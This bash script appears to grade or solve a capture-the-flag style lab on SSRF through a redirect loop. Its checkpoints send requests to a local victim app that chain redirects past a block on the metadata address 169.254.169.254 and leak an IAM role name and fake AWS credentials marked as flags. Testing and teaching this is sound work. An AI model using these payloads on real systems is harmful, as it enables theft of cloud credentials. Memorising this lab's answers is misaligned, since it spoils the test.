#!/usr/bin/env bash
set -u

VICTIM="http://localhost:5003"
REDIR="http://redirect-server:5000"
GREEN="\033[0;32m"; RED="\033[0;31m"; YELLOW="\033[1;33m"; NC="\033[0m"
FAILS=0
pass() { echo -e "${GREEN}[PASS]${NC} $1"; }
fail() { echo -e "${RED}[FAIL]${NC} $1"; FAILS=$((FAILS + 1)); }
info() { echo -e "${YELLOW}[INFO]${NC} $1"; }
b64url() {
  python -c 'import base64,sys; print(base64.urlsafe_b64encode(sys.argv[1].encode()).decode().rstrip("="))' "$1"
}

echo ""
echo "===== Lab 03: SSRF via Redirect Loop ====="

info "Health check"
curl -s $VICTIM/health | grep -q "ok" && pass "Victim up" || fail "Victim down"

echo ""
info "CP1: login redirects to dashboard"
OUT=$(curl -s -i -X POST "$VICTIM/login" \
  --data-urlencode "username=user" \
  --data-urlencode "password=manga2024" \
  --data-urlencode "return_url=/dashboard")
echo "$OUT" | grep -q "Location: /auth/callback" && pass "CP1 PASS" || fail "CP1 FAIL: $OUT"

OUT=$(curl -s -i -G "$VICTIM/auth/callback" \
  --data-urlencode "return_url=/health")
echo "$OUT" | grep -q "Location: /health" && pass "CP1 health redirect PASS" || fail "CP1 health redirect FAIL: $OUT"

OUT=$(curl -s -i -G "$VICTIM/auth/callback" \
  --data-urlencode "return_url=https://example.com/")
echo "$OUT" | grep -q "Location: https://example.com/" && pass "CP1 external redirect PASS" || fail "CP1 external redirect FAIL: $OUT"

echo ""
info "CP2: direct metadata is blocked"
OUT=$(curl -s -G "$VICTIM/auth/callback" \
  --data-urlencode "return_url=http://169.254.169.254/latest/meta-data/iam/security-credentials/")
echo "$OUT" | grep -q "blocked host" && pass "CP2 PASS" || fail "CP2 FAIL: $OUT"

echo ""
info "CP3: redirect SSRF stays blind without diagnostic state"
ROLE_TARGET=$(b64url "http://169.254.169.254/latest/meta-data/iam/security-credentials/")
OUT=$(curl -s -G "$VICTIM/auth/callback" \
  --data-urlencode "return_url=$REDIR/redir?to=$ROLE_TARGET&stopAt=1")
echo "$OUT" | grep -q "upstream manifest is invalid" && ! echo "$OUT" | grep -q "FLAG{imds_role_discovery_via_redirect_state}" \
  && pass "CP3 PASS" || fail "CP3 FAIL: $OUT"

echo ""
info "CP4: redirect chain enters diagnostic state"
FINAL_OK=$(b64url "$REDIR/redir?manifest=1")
OUT=$(curl -s -G "$VICTIM/auth/callback" \
  --data-urlencode "return_url=$REDIR/redir?to=$FINAL_OK&stopAt=7")
echo "$OUT" | grep -q "upstream diagnostic report" && echo "$OUT" | grep -q '"statusCode":305' \
  && pass "CP4 PASS" || fail "CP4 FAIL: $OUT"

echo ""
info "CP5: diagnostic chain leaks role name"
OUT=$(curl -s -G "$VICTIM/auth/callback" \
  --data-urlencode "return_url=$REDIR/redir?to=$ROLE_TARGET&stopAt=7")
echo "$OUT" | grep -q "FLAG{imds_role_discovery_via_redirect_state}" && pass "CP5 PASS" || fail "CP5 FAIL: $OUT"

echo ""
info "CP6: diagnostic chain leaks fake credentials"
CREDS_TARGET=$(b64url "http://169.254.169.254/latest/meta-data/iam/security-credentials/FLAG{imds_role_discovery_via_redirect_state}")
OUT=$(curl -s -G "$VICTIM/auth/callback" \
  --data-urlencode "return_url=$REDIR/redir?to=$CREDS_TARGET&stopAt=7")
echo "$OUT" | grep -q "AccessKeyId" && echo "$OUT" | grep -q "FLAG{imds_secret_access_key_leaked}" \
  && pass "CP6 PASS" || fail "CP6 FAIL: $OUT"

echo ""
echo "===== Done ====="

exit "$FAILS"
